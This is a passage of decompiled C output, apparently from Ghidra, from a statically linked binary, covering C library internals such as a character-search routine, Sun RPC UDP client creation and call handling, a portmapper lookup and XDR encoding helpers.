      } while (*(char *)puVar2 != param_2);
      return puVar2;
    }
    puVar3 = puVar2 + -1;
    uVar1 = (uVar4 << 0x20 | uVar4) ^ *puVar3;
    if (((uVar1 + 0x7efefefefefefeff ^ ~uVar1) & 0x8101010101010100) != 0) {
      if (*(char *)((long)puVar2 + -1) == param_2) {
        return (ulong *)((long)puVar2 + -1);
      }
      if (*(char *)((long)puVar2 + -2) == param_2) {
        return (ulong *)((long)puVar2 + -2);
      }
      if (*(char *)((long)puVar2 + -3) == param_2) {
        return (ulong *)((long)puVar2 + -3);
      }
      if (*(char *)((long)puVar2 + -4) == param_2) {
        return (ulong *)((long)puVar2 + -4);
      }
      if (*(char *)((long)puVar2 + -5) == param_2) {
        return (ulong *)((long)puVar2 + -5);
      }
      if (*(char *)((long)puVar2 + -6) == param_2) {
        return (ulong *)((long)puVar2 + -6);
      }
      if (*(char *)((long)puVar2 + -7) == param_2) {
        return (ulong *)((long)puVar2 + -7);
      }
      if ((char)*puVar3 == param_2) {
        return puVar3;
      }
    }
    param_3 = param_3 - 8;
    puVar2 = puVar3;
  } while( true );
}



void FUN_00416c4c(void)

{
  long *plVar1;
  long lVar2;
  
  lVar2 = FUN_004157f5();
  plVar1 = *(long **)(lVar2 + 200);
  if (plVar1 != (long *)0x0) {
    if (*plVar1 != 0) {
      (**(code **)(*(long *)(*plVar1 + 8) + 0x20))();
    }
    FUN_00414693(plVar1);
    return;
  }
  return;
}



ulong FUN_00416c78(undefined8 param_1,long param_2,long param_3,undefined8 param_4,
                  undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  code *pcVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  int iVar6;
  long lVar7;
  long *plVar8;
  undefined1 *puVar9;
  int *piVar10;
  uint *puVar11;
  ulong uVar12;
  undefined8 *puVar13;
  undefined1 local_4d8 [31];
  undefined1 local_4b9 [1001];
  undefined8 uStack_d0;
  undefined1 auStack_c8 [24];
  undefined8 local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  undefined1 local_98 [32];
  undefined8 local_78;
  undefined8 local_70;
  undefined8 local_68;
  undefined8 local_60;
  undefined2 local_58;
  undefined2 local_56;
  undefined1 local_54 [12];
  long local_48;
  int local_3c [3];
  
  puVar13 = (undefined8 *)auStack_c8;
  uStack_d0 = 0x416caf;
  local_b0 = param_6;
  local_a8 = param_5;
  local_a0 = param_4;
  lVar7 = FUN_004157f5();
  plVar8 = *(long **)(lVar7 + 200);
  if (plVar8 == (long *)0x0) {
    uStack_d0 = 0x416ccd;
    plVar8 = (long *)FUN_00414368(1,0x30);
    if (plVar8 == (long *)0x0) {
      return 0;
    }
    *(long **)(lVar7 + 200) = plVar8;
  }
  if (plVar8[5] == 0) {
    uStack_d0 = 0x416cf4;
    puVar9 = (undefined1 *)FUN_00413b00(0x100);
    plVar8[5] = (long)puVar9;
    *puVar9 = 0;
    *(undefined4 *)(plVar8 + 1) = 0xffffffff;
  }
  if (((plVar8[4] != 0) && (plVar8[2] == param_2)) && (plVar8[3] == param_3)) {
    uStack_d0 = 0x416d28;
    iVar6 = FUN_0041314c(plVar8[5],param_1);
    if (iVar6 == 0) goto LAB_00416e6b;
  }
  plVar8[4] = 0;
  if ((int)plVar8[1] != -1) {
    uStack_d0 = 0x416d48;
    FUN_00410f28();
    *(undefined4 *)(plVar8 + 1) = 0xffffffff;
  }
  if (*plVar8 != 0) {
    uStack_d0 = 0x416d61;
    (**(code **)(*(long *)(*plVar8 + 8) + 0x20))();
    *plVar8 = 0;
  }
  lVar7 = 0x400;
  puVar9 = local_4b9;
  puVar13 = (undefined8 *)local_4d8;
  while( true ) {
    *(undefined8 *)((long)puVar13 + -8) = 0x416dc9;
    iVar6 = FUN_0041907c(param_1,local_98,(ulong)puVar9 & 0xfffffffffffffff0,lVar7,&local_48,
                         local_3c);
    if ((iVar6 == 0) && (local_48 != 0)) break;
    if (local_3c[0] != -1) {
      return 0xd;
    }
    *(undefined8 *)((long)puVar13 + -8) = 0x416d8f;
    piVar10 = (int *)FUN_0040c803();
    if (*piVar10 != 0x22) {
      return 0xd;
    }
    lVar7 = lVar7 * 2;
    puVar9 = (undefined1 *)((long)puVar13 + -(lVar7 + 0x10) + 0x1f);
    puVar13 = (undefined8 *)((long)puVar13 + -(lVar7 + 0x10));
  }
  local_60 = 0;
  local_68 = 5;
  iVar6 = *(int *)(local_48 + 0x14);
  uVar1 = **(undefined8 **)(local_48 + 0x18);
  *(undefined8 *)((long)puVar13 + -8) = 0x416dfe;
  FUN_00412e50(local_54,uVar1,(long)iVar6);
  uVar4 = local_60;
  uVar1 = local_68;
  local_58 = 2;
  local_56 = 0;
  *(undefined8 *)((long)puVar13 + -8) = 0x416e25;
  lVar7 = FUN_004172af(&local_58,param_2,param_3,uVar1,uVar4,plVar8 + 1);
  *plVar8 = lVar7;
  if (lVar7 == 0) {
    *(undefined8 *)((long)puVar13 + -8) = 0x416e33;
    puVar11 = (uint *)FUN_00415919();
    return (ulong)*puVar11;
  }
  lVar7 = plVar8[5];
  plVar8[4] = 1;
  plVar8[2] = param_2;
  plVar8[3] = param_3;
  *(undefined8 *)((long)puVar13 + -8) = 0x416e5f;
  FUN_00413334(lVar7,param_1,0xff);
  *(undefined1 *)(plVar8[5] + 0xff) = 0;
LAB_00416e6b:
  uVar5 = local_a0;
  uVar4 = local_a8;
  uVar1 = local_b0;
  local_78 = 0x19;
  local_70 = 0;
  lVar7 = *plVar8;
  puVar2 = *(undefined8 **)(lVar7 + 8);
  *puVar13 = 0x19;
  puVar13[1] = 0;
  pcVar3 = (code *)*puVar2;
  puVar13[-1] = 0x416eb3;
  uVar12 = (*pcVar3)(lVar7,uVar5,uVar4,uVar1,param_7,param_8);
  if ((int)uVar12 != 0) {
    plVar8[4] = 0;
    return uVar12;
  }
  return uVar12;
}



undefined8 *
FUN_00417006(undefined8 *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
            undefined8 param_5,int *param_6,int param_7,int param_8)

{
  int *piVar1;
  ushort uVar2;
  int iVar3;
  undefined8 *puVar4;
  int *piVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  undefined8 uVar8;
  uint uVar9;
  uint uVar10;
  undefined8 local_a8;
  undefined4 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined4 local_40;
  undefined4 local_3c [3];
  
  puVar4 = (undefined8 *)FUN_00413b00(0x18);
  uVar10 = param_7 + 3U & 0xfffffffc;
  uVar9 = param_8 + 3U & 0xfffffffc;
  piVar5 = (int *)FUN_00413b00((ulong)uVar10 + 0xa0 + (ulong)uVar9);
  if (puVar4 == (undefined8 *)0x0 || piVar5 == (int *)0x0) {
    puVar6 = (undefined4 *)FUN_00415919();
    FUN_00419b68("clntudp_create: out of memory\n",PTR_DAT_00528930);
    *puVar6 = 0xc;
    puVar6[4] = 0xc;
  }
  else {
    *(ulong *)(piVar5 + 0x24) = (long)piVar5 + (ulong)uVar9 + 0x9c;
    if (*(short *)((long)param_1 + 2) == 0) {
      uVar2 = FUN_004179a4(param_1,param_2,param_3,0x11);
      if (uVar2 == 0) goto LAB_0041727d;
      *(ushort *)((long)param_1 + 2) = uVar2 >> 8 | uVar2 << 8;
    }
    puVar4[1] = &PTR_FUN_00528d40;
    puVar4[2] = piVar5;
    *(undefined8 *)(piVar5 + 2) = *param_1;
    uVar8 = param_1[1];
    piVar1 = piVar5 + 0x16;
    *(undefined8 *)(piVar5 + 10) = param_5;
    piVar5[6] = 0x10;
    piVar5[0xc] = -1;
    piVar5[0xd] = -1;
    piVar5[0xe] = -1;
    piVar5[0xf] = -1;
    *(undefined8 *)(piVar5 + 4) = uVar8;
    piVar5[0x23] = uVar10;
    piVar5[0x26] = uVar9;
    *(undefined8 *)(piVar5 + 8) = param_4;
    local_a8 = FUN_00417928();
    local_a0 = 0;
    local_98 = 2;
    local_90 = param_2;
    local_88 = param_3;
    FUN_00418e78(piVar1,*(undefined8 *)(piVar5 + 0x24),uVar10,0);
    iVar3 = FUN_00417bf3(piVar1,&local_a8);
    if (iVar3 != 0) {
      iVar3 = (**(code **)(*(long *)(piVar5 + 0x18) + 0x20))(piVar1);
      piVar5[0x22] = iVar3;
      if (*param_6 < 0) {
        local_3c[0] = 1;
        iVar3 = FUN_0041388c(2,2,0x11);
        *param_6 = iVar3;
        if (iVar3 < 0) {
          puVar6 = (undefined4 *)FUN_00415919();
          *puVar6 = 0xc;
          puVar7 = (undefined4 *)FUN_0040c803();
          puVar6[4] = *puVar7;
          goto LAB_0041727d;
        }
        FUN_0041a384(iVar3,0);
        FUN_00415cf4(*param_6,0x5421,local_3c);
        local_40 = 1;
        FUN_00413854(*param_6,0,0xb,&local_40,4);
        piVar5[1] = 1;
      }
      else {
        piVar5[1] = 0;
      }
      *piVar5 = *param_6;
      uVar8 = FUN_0041a24e();
      *puVar4 = uVar8;
      return puVar4;
    }
  }
LAB_0041727d:
  if (piVar5 != (int *)0x0) {
    FUN_00414693(piVar5);
  }
  if (puVar4 != (undefined8 *)0x0) {
    FUN_00414693(puVar4);
  }
  return (undefined8 *)0x0;
}



void FUN_004172af(void)

{
  FUN_00417006();
  return;
}



void FUN_004172d6(long param_1)

{
  undefined4 *puVar1;
  
  puVar1 = *(undefined4 **)(param_1 + 0x10);
  if (puVar1[1] != 0) {
    FUN_00410f28(*puVar1);
  }
  if (*(code **)(*(long *)(puVar1 + 0x18) + 0x38) != (code *)0x0) {
    (**(code **)(*(long *)(puVar1 + 0x18) + 0x38))(puVar1 + 0x16);
  }
  FUN_00414693(puVar1);
  FUN_00414693(param_1);
  return;
}



undefined4
FUN_00417316(long *param_1,undefined8 param_2,code *param_3,undefined8 param_4,undefined8 param_5,
            undefined8 param_6,long param_7,long param_8)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  code *pcVar4;
  undefined8 uVar5;
  undefined1 auVar6 [16];
  int iVar7;
  int iVar8;
  undefined4 *puVar9;
  ulong uVar10;
  int *piVar11;
  long lVar12;
  long extraout_RDX;
  long lVar13;
  short **ppsVar14;
  undefined1 *puVar15;
  undefined8 *puVar16;
  undefined4 *puVar17;
  short **ppsVar18;
  undefined4 *puVar19;
  bool bVar20;
  undefined8 local_2408;
  undefined8 local_2400;
  undefined8 local_23f8;
  code *local_23f0;
  long *local_23e8;
  int local_23dc;
  int local_23d8;
  int local_23d4;
  long local_23d0;
  long local_23c8;
  long local_23c0;
  long local_23b8;
  undefined8 local_23b0;
  short *local_23a8;
  int local_23a0;
  long *local_2398;
  undefined8 local_2390;
  ulong local_2388;
  ulong local_2380;
  uint local_2378;
  undefined1 local_148 [24];
  undefined4 local_130 [2];
  long local_128;
  undefined8 local_110;
  undefined8 local_108;
  undefined1 local_e8 [48];
  undefined4 local_b8 [4];
  byte local_a8;
  short local_88;
  short local_86;
  undefined1 local_84 [12];
  int local_78 [2];
  short **local_70;
  long local_68;
  long local_60;
  undefined1 local_58 [16];
  undefined4 local_48;
  undefined2 local_44;
  byte local_42;
  undefined4 local_3c [3];
  
  puVar16 = &local_2408;
  puVar3 = (undefined4 *)param_1[2];
  lVar12 = *(long *)(puVar3 + 10) % 1000;
  local_23d8 = (int)*(undefined8 *)(puVar3 + 8) * 1000 + (int)(*(long *)(puVar3 + 10) / 1000);
  local_23c0 = param_8;
  local_23b8 = param_7;
  if (*(long *)(puVar3 + 0xe) != -1) {
    local_23c0 = *(long *)(puVar3 + 0xe);
    local_23b8 = *(long *)(puVar3 + 0xc);
  }
  local_23dc = 0;
  local_23d4 = 2;
  local_23d0 = 0;
  local_23c8 = 0;
  local_2408 = param_6;
  local_2400 = param_5;
  local_23f8 = param_4;
  local_23f0 = param_3;
  local_23e8 = param_1;
  local_23b0 = param_2;
LAB_00417404:
  puVar9 = puVar3 + 0x16;
  puVar15 = (undefined1 *)puVar16;
  if (local_23f0 == (code *)0x0) goto LAB_004174ea;
  uVar1 = puVar3[0x22];
  puVar3[0x16] = 0;
  pcVar4 = *(code **)(*(long *)(puVar3 + 0x18) + 0x28);
  *(undefined8 *)((long)puVar16 + -8) = 0x417432;
  (*pcVar4)(puVar9,uVar1,lVar12);
  **(int **)(puVar3 + 0x24) = **(int **)(puVar3 + 0x24) + 1;
  pcVar4 = *(code **)(*(long *)(puVar3 + 0x18) + 8);
  *(undefined8 *)((long)puVar16 + -8) = 0x41744d;
  iVar7 = (*pcVar4)(puVar9,&local_23b0);
  if (iVar7 != 0) {
    lVar12 = *local_23e8;
    pcVar4 = *(code **)(*(long *)(lVar12 + 0x38) + 8);
    *(undefined8 *)((long)puVar16 + -8) = 0x417465;
    iVar7 = (*pcVar4)(lVar12,puVar9);
    pcVar4 = local_23f0;
    uVar5 = local_23f8;
    if (iVar7 != 0) {
      *(undefined8 *)((long)puVar16 + -8) = 0x41747b;
      iVar7 = (*pcVar4)(puVar9,uVar5);
      if (iVar7 != 0) {
        pcVar4 = *(code **)(*(long *)(puVar3 + 0x18) + 0x20);
        *(undefined8 *)((long)puVar16 + -8) = 0x41749c;
        local_23dc = (*pcVar4)(puVar9);
        do {
          lVar13 = (long)local_23dc;
          uVar5 = *(undefined8 *)(puVar3 + 0x24);
          uVar1 = puVar3[6];
          uVar2 = *puVar3;
          *(undefined8 *)(puVar15 + -8) = 0x4174c9;
          lVar12 = FUN_00413824(uVar2,uVar5,lVar13,0,puVar3 + 2,uVar1);
          if (lVar12 != lVar13) {
            *(undefined8 *)(puVar15 + -8) = 0x4173a0;
            puVar9 = (undefined4 *)FUN_0040c803();
            uVar1 = *puVar9;
            puVar3[0x10] = 3;
            puVar3[0x12] = uVar1;
            return 3;
          }
          if ((local_23b8 == 0) && (local_23c0 == 0)) break;
LAB_004174ea:
          puVar17 = &DAT_0053c1e0;
          puVar19 = local_130;
          for (lVar12 = 6; lVar12 != 0; lVar12 = lVar12 + -1) {
            *puVar19 = *puVar17;
            puVar17 = puVar17 + 1;
            puVar19 = puVar19 + 1;
          }
          local_108 = local_2400;
          local_110 = local_2408;
          local_48 = *puVar3;
          local_44 = 1;
LAB_00417527:
          iVar7 = local_23d8;
          *(undefined8 *)(puVar15 + -8) = 0x41753b;
          iVar7 = FUN_004112d8(&local_48,1,iVar7);
          if (iVar7 == -1) {
            *(undefined8 *)(puVar15 + -8) = 0x417663;
            piVar11 = (int *)FUN_0040c803();
            iVar7 = *piVar11;
            bVar20 = iVar7 == 4;
            goto LAB_00417804;
          }
          if (iVar7 != 0) {
            puVar16 = (undefined8 *)puVar15;
            if ((local_42 & 8) != 0) {
              local_23a8 = &local_88;
              local_23a0 = 0x10;
              local_2390 = 1;
              local_2378 = 0;
              local_2380 = 0x100;
              lVar13 = -((long)(local_23dc + 0x100) + 0x1eU & 0xfffffffffffffff0);
              local_60 = (long)local_23dc;
              local_2388 = (ulong)(puVar15 + lVar13 + 0xf) & 0xfffffffffffffff0;
              lVar12 = local_2388 + 0x100;
              local_2398 = &local_68;
              uVar1 = *puVar3;
              *(undefined8 *)(puVar15 + lVar13 + -8) = 0x41770a;
              local_68 = lVar12;
              iVar7 = FUN_004137b8(uVar1,&local_23a8,0x2000);
              puVar16 = (undefined8 *)(puVar15 + lVar13);
              if (-1 < iVar7) {
                uVar5 = *(undefined8 *)(puVar3 + 0x24);
                *(undefined8 *)(puVar15 + lVar13 + -8) = 0x417727;
                iVar8 = FUN_00419bf6(lVar12,uVar5,(long)iVar7);
                puVar16 = (undefined8 *)(puVar15 + lVar13);
                if ((iVar8 == 0) &&
                   (puVar16 = (undefined8 *)(puVar15 + lVar13), (local_2378 & 0x2000) != 0)) {
                  if (iVar7 < 0xc || local_23a0 != 0) {
                    puVar16 = (undefined8 *)(puVar15 + lVar13);
                    if ((local_23a0 == 0x10) &&
                       (puVar16 = (undefined8 *)(puVar15 + lVar13), local_88 == 2)) {
                      *(undefined8 *)(puVar15 + lVar13 + -8) = 0x417770;
                      iVar7 = FUN_00419bf6(local_84,puVar3 + 3,4);
                      puVar16 = (undefined8 *)(puVar15 + lVar13);
                      if ((iVar7 == 0) &&
                         (puVar16 = (undefined8 *)(puVar15 + lVar13),
                         local_86 == *(short *)((long)puVar3 + 10))) goto LAB_00417780;
                    }
                  }
                  else {
LAB_00417780:
                    uVar10 = 0;
                    if (0xf < local_2380) {
                      uVar10 = local_2388;
                    }
                    while (puVar16 = (undefined8 *)(puVar15 + lVar13), uVar10 != 0) {
                      if (*(long *)(uVar10 + 8) == 0xb00000000) {
                        iVar7 = *(int *)(uVar10 + 0x10);
                        goto LAB_0041780a;
                      }
                      *(undefined8 *)(puVar15 + lVar13 + -8) = 0x4177b4;
                      uVar10 = FUN_00419970(&local_23a8);
                    }
                  }
                }
              }
            }
            do {
              local_3c[0] = 0x10;
              iVar7 = puVar3[0x26];
              uVar1 = *puVar3;
              *(undefined8 *)((long)puVar16 + -8) = 0x4177e9;
              iVar7 = FUN_00413788(uVar1,puVar3 + 0x27,(long)iVar7,0,local_58,local_3c);
              puVar15 = (undefined1 *)puVar16;
              if (-1 < iVar7) {
                if ((iVar7 < 4) ||
                   ((local_23f0 != (code *)0x0 && (puVar3[0x27] != **(int **)(puVar3 + 0x24)))))
                goto LAB_00417527;
                *(undefined8 *)((long)puVar16 + -8) = 0x41786d;
                FUN_00418e78(local_e8,puVar3 + 0x27,iVar7,1);
                *(undefined8 *)((long)puVar16 + -8) = 0x417878;
                iVar7 = FUN_00417cb8(local_e8,local_148);
                if (iVar7 == 0) {
                  puVar3[0x10] = 2;
                }
                else {
                  *(undefined8 *)((long)puVar16 + -8) = 0x41788d;
                  FUN_00417b0c(local_148,puVar3 + 0x10);
                  if (puVar3[0x10] == 0) {
                    lVar12 = *local_23e8;
                    pcVar4 = *(code **)(*(long *)(lVar12 + 0x38) + 0x10);
                    *(undefined8 *)((long)puVar16 + -8) = 0x4178ad;
                    iVar7 = (*pcVar4)(lVar12,local_130);
                    if (iVar7 == 0) {
                      puVar3[0x10] = 7;
                      puVar3[0x12] = 6;
                    }
                    if (local_128 != 0) {
                      *puVar9 = 2;
                      *(undefined8 *)((long)puVar16 + -8) = 0x4178df;
                      FUN_00417d10(puVar9,local_130);
                    }
                  }
                  else if (0 < local_23d4) {
                    pcVar4 = *(code **)(*(long *)(*local_23e8 + 0x38) + 0x18);
                    *(undefined8 *)((long)puVar16 + -8) = 0x4178fb;
                    iVar7 = (*pcVar4)();
                    if (iVar7 != 0) {
                      local_23d4 = local_23d4 + -1;
                      lVar12 = extraout_RDX;
                      goto LAB_00417404;
                    }
                  }
                }
                return puVar3[0x10];
              }
              *(undefined8 *)((long)puVar16 + -8) = 0x4177f5;
              piVar11 = (int *)FUN_0040c803();
            } while (*piVar11 == 4);
            *(undefined8 *)((long)puVar16 + -8) = 0x4177ff;
            piVar11 = (int *)FUN_0040c803();
            iVar7 = *piVar11;
            bVar20 = iVar7 == 0xb;
LAB_00417804:
            if (!bVar20) {
LAB_0041780a:
              puVar3[0x12] = iVar7;
              goto LAB_0041780f;
            }
            goto LAB_00417527;
          }
          uVar1 = *puVar3;
          local_70 = &local_23a8;
          local_78[0] = 0x2260;
          *(undefined8 *)(puVar15 + -8) = 0x417575;
          iVar7 = FUN_00415cf4(uVar1,0x8912,local_78);
          if (iVar7 != 0) {
LAB_0041780f:
            puVar3[0x10] = 4;
            return 4;
          }
          auVar6._8_8_ = 0;
          auVar6._0_8_ = (long)local_78[0];
          iVar7 = SUB164(auVar6 / ZEXT816(0x28),0);
          ppsVar14 = local_70;
          while( true ) {
            if (iVar7 < 1) goto LAB_0041780f;
            ppsVar18 = ppsVar14;
            puVar17 = local_b8;
            for (lVar12 = 10; lVar12 != 0; lVar12 = lVar12 + -1) {
              *puVar17 = *(undefined4 *)ppsVar18;
              ppsVar18 = (short **)((long)ppsVar18 + 4);
              puVar17 = puVar17 + 1;
            }
            *(undefined8 *)(puVar15 + -8) = 0x4175bf;
            iVar8 = FUN_00415cf4(uVar1,0x8913,local_b8);
            if (iVar8 < 0) goto LAB_0041780f;
            if (((local_a8 & 1) != 0) && (*(short *)(ppsVar14 + 2) == 2)) break;
            iVar7 = iVar7 + -1;
            ppsVar14 = ppsVar14 + 5;
          }
          local_23c8 = local_23c8 + *(long *)(puVar3 + 8);
          for (local_23d0 = local_23d0 + *(long *)(puVar3 + 10); 999999 < local_23d0;
              local_23d0 = local_23d0 + -1000000) {
            local_23c8 = local_23c8 + 1;
          }
        } while ((local_23c8 < local_23b8) ||
                ((local_23c8 == local_23b8 && (local_23d0 < local_23c0))));
        puVar3[0x10] = 5;
        return 5;
      }
    }
  }
  puVar3[0x10] = 1;
  return 1;
}



undefined8 FUN_00417928(void)

{
  undefined1 auStack_48 [32];
  ulong local_28;
  ulong local_20;
  undefined8 local_10;
  
  FUN_0040fede(auStack_48,FUN_0041082d,&DAT_0052f540);
  FUN_00410a11(&DAT_0052f540);
  if (DAT_0052f568 == 0) {
    FUN_00411088(&local_28,0);
    FUN_004197a4(local_20 ^ local_28,&DAT_0052f570);
    DAT_0052f568 = 1;
  }
  FUN_0041975c(&DAT_0052f570,&local_10);
  FUN_0040ff83(auStack_48,1);
  return local_10;
}



short FUN_004179a4(long param_1,undefined8 param_2,undefined8 param_3,uint param_4)

{
  int iVar1;
  long lVar2;
  undefined4 *puVar3;
  undefined8 local_68;
  undefined8 local_60;
  ulong local_58;
  undefined8 local_50;
  undefined4 local_40;
  short local_3a [5];
  
  local_3a[0] = 0;
  local_40 = 0xffffffff;
  *(undefined2 *)(param_1 + 2) = 0x6f00;
  lVar2 = FUN_00417006(param_1,100000,2,5,0,&local_40,400,400);
  if (lVar2 != 0) {
    puVar3 = (undefined4 *)FUN_00415919();
    local_58 = (ulong)param_4;
    local_50 = 0;
    local_68 = param_2;
    local_60 = param_3;
    iVar1 = (*(code *)**(undefined8 **)(lVar2 + 8))
                      (lVar2,3,FUN_00417ac0,&local_68,&LAB_00418a61,local_3a,0x3c,0);
    if (iVar1 == 0) {
      if (local_3a[0] == 0) {
        *puVar3 = 0xf;
      }
    }
    else {
      *puVar3 = 0xe;
      (**(code **)(*(long *)(lVar2 + 8) + 0x10))(lVar2,puVar3 + 2);
    }
    (**(code **)(*(long *)(lVar2 + 8) + 0x20))(lVar2);
  }
  *(undefined2 *)(param_1 + 2) = 0;
  return local_3a[0];
}



undefined8 FUN_00417ac0(undefined8 param_1,long param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 extraout_RDX;
  undefined8 uStack_18;
  
  iVar1 = FUN_0041885d();
  if (iVar1 != 0) {
    iVar1 = FUN_0041885d(param_1,param_2 + 8);
    if (iVar1 != 0) {
      iVar1 = FUN_0041885d(param_1,param_2 + 0x10);
      if (iVar1 != 0) {
        uVar2 = FUN_0041885d(param_1,param_2 + 0x18,extraout_RDX,uStack_18);
        return uVar2;
      }
    }
  }
  return 0;
}



void FUN_00417b0c(long param_1,int *param_2)

{
  uint uVar1;
  int iVar2;
  ulong uVar3;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    if (*(uint *)(param_1 + 0x30) == 0) {
      *param_2 = 0;
      return;
    }
    uVar3 = (ulong)*(uint *)(param_1 + 0x30);
    switch(uVar3) {
    case 1:
      *param_2 = 8;
      break;
    case 2:
      *param_2 = 9;
      break;
    case 3:
      *param_2 = 10;
      break;
    case 4:
      *param_2 = 0xb;
      break;
    case 5:
      *param_2 = 0xc;
      break;
    default:
      *param_2 = 0x10;
      param_2[2] = 0;
      param_2[3] = 0;
      goto LAB_00417ba6;
    }
  }
  else {
    if (*(int *)(param_1 + 0x10) != 1) {
      *param_2 = 0x10;
      *(ulong *)(param_2 + 2) = (ulong)*(uint *)(param_1 + 0x10);
      goto LAB_00417bb9;
    }
    uVar1 = *(uint *)(param_1 + 0x18);
    if (uVar1 == 1) {
      *param_2 = 7;
      goto LAB_00417bb9;
    }
    if (uVar1 == 6) {
      *param_2 = 6;
      goto LAB_00417bb9;
    }
    *param_2 = 0x10;
    param_2[2] = 1;
    param_2[3] = 0;
    uVar3 = (ulong)uVar1;
LAB_00417ba6:
    *(ulong *)(param_2 + 4) = uVar3;
  }
LAB_00417bb9:
  iVar2 = *param_2;
  if (iVar2 == 7) {
    param_2[2] = *(int *)(param_1 + 0x20);
    return;
  }
  if (iVar2 == 9) {
    *(undefined8 *)(param_2 + 2) = *(undefined8 *)(param_1 + 0x38);
    *(undefined8 *)(param_2 + 4) = *(undefined8 *)(param_1 + 0x40);
  }
  else if (iVar2 == 6) {
    *(undefined8 *)(param_2 + 2) = *(undefined8 *)(param_1 + 0x20);
    *(undefined8 *)(param_2 + 4) = *(undefined8 *)(param_1 + 0x28);
    return;
  }
  return;
}



undefined8 FUN_00417bf3(int *param_1,long param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 extraout_RDX;
  undefined8 uStack_18;
  
  *(undefined4 *)(param_2 + 8) = 0;
  *(undefined8 *)(param_2 + 0x10) = 2;
  if (*param_1 == 0) {
    iVar1 = FUN_0041885d();
    if (iVar1 != 0) {
      iVar1 = FUN_00418b76(param_1,param_2 + 8);
      if (iVar1 != 0) {
        iVar1 = FUN_0041885d(param_1,param_2 + 0x10);
        if (iVar1 != 0) {
          iVar1 = FUN_0041885d(param_1,param_2 + 0x18);
          if (iVar1 != 0) {
            uVar2 = FUN_0041885d(param_1,param_2 + 0x20,extraout_RDX,uStack_18);
            return uVar2;
          }
        }
      }
    }
  }
  return 0;
}



undefined8 FUN_00417c61(undefined8 param_1,int *param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 extraout_RDX;
  undefined8 uStack_18;
  
  iVar1 = FUN_00418b76();
  if (iVar1 != 0) {
    if (*param_2 == 0) {
      iVar1 = FUN_0041885d(param_1,param_2 + 2);
      if (iVar1 != 0) {
        uVar2 = FUN_0041885d(param_1,param_2 + 4);
        return uVar2;
      }
    }
    else if (*param_2 == 1) {
      uVar2 = FUN_00418b76(param_1,param_2 + 2,extraout_RDX,param_4,uStack_18);
      return uVar2;
    }
  }
  return 0;
}



undefined8 FUN_00417cb8(undefined8 param_1,long param_2)

{
  int iVar1;
  undefined8 uVar2;
  
  iVar1 = FUN_0041885d();
  if (iVar1 != 0) {
    iVar1 = FUN_00418b76(param_1,param_2 + 8);
    if ((iVar1 != 0) && (*(int *)(param_2 + 8) == 1)) {
      uVar2 = FUN_00418c55(param_1,param_2 + 0x10,param_2 + 0x18,&DAT_0041f6c0,0);
      return uVar2;
    }
  }
  return 0;
}



undefined8 FUN_00417d10(undefined8 param_1,long param_2)

{
  int iVar1;
  undefined8 uVar2;
  
  iVar1 = FUN_00418b76();
  if (iVar1 != 0) {
    uVar2 = FUN_00418db2(param_1,param_2 + 8,param_2 + 0x10,400);
    return uVar2;
  }
  return 0;
}



undefined8 FUN_00417d43(undefined8 param_1,long param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 extraout_RDX;
  undefined8 uStack_18;
  
  iVar1 = FUN_00417d10();
  if ((iVar1 != 0) && (iVar1 = FUN_00418b76(param_1,param_2 + 0x18), iVar1 != 0)) {
    if (*(int *)(param_2 + 0x18) == 0) {
                    // WARNING: Could not recover jumptable at 0x00417d8c. Too many branches
                    // WARNING: Treating indirect jump as call
      uVar2 = (**(code **)(param_2 + 0x28))(param_1,*(undefined8 *)(param_2 + 0x20));
      return uVar2;
    }
    if (*(int *)(param_2 + 0x18) != 2) {
      return 1;
    }
    iVar1 = FUN_0041885d(param_1,param_2 + 0x20);
    if (iVar1 != 0) {
      uVar2 = FUN_0041885d(param_1,param_2 + 0x28,extraout_RDX,uStack_18);
      return uVar2;
    }
  }
  return 0;
}



void FUN_00417db4(long param_1,undefined8 param_2,undefined8 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined1 auStack_68 [8];
  undefined4 local_60;
  undefined4 local_58;
  undefined4 local_50 [6];
  undefined4 local_38;
  undefined8 local_30;
  undefined8 local_28;
  
  local_60 = 1;
  local_58 = 0;
  puVar2 = (undefined4 *)(param_1 + 0x28);
  puVar3 = local_50;
  for (lVar1 = 6; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar3 = *puVar2;
    puVar2 = puVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  local_38 = 0;
  local_30 = param_3;
  local_28 = param_2;
  (**(code **)(*(long *)(param_1 + 8) + 0x18))(param_1,auStack_68);
  return;
}



void FUN_00417ed8(long param_1,undefined4 param_2)

{
  undefined1 auStack_68 [8];
  undefined4 local_60;
  undefined4 local_58;
  undefined4 local_50;
  undefined4 local_48;
  
  local_60 = 1;
  local_58 = 1;
  local_50 = 1;
  local_48 = param_2;
  (**(code **)(*(long *)(param_1 + 8) + 0x18))(param_1,auStack_68);
  return;
}



void FUN_00417f11(long param_1)

{
  long lVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined1 auStack_68 [8];
  undefined4 local_60;
  undefined4 local_58;
  undefined4 local_50 [6];
  undefined4 local_38;
  
  local_60 = 1;
  local_58 = 0;
  puVar2 = (undefined4 *)(param_1 + 0x28);
  puVar3 = local_50;
  for (lVar1 = 6; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar3 = *puVar2;
    puVar2 = puVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  local_38 = 1;
  (**(code **)(*(long *)(param_1 + 8) + 0x18))(param_1,auStack_68);
  return;
}



void FUN_00417f56(long param_1,undefined8 param_2,undefined8 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined1 auStack_68 [8];
  undefined4 local_60;
  undefined4 local_58;
  undefined4 local_50 [6];
  undefined4 local_38;
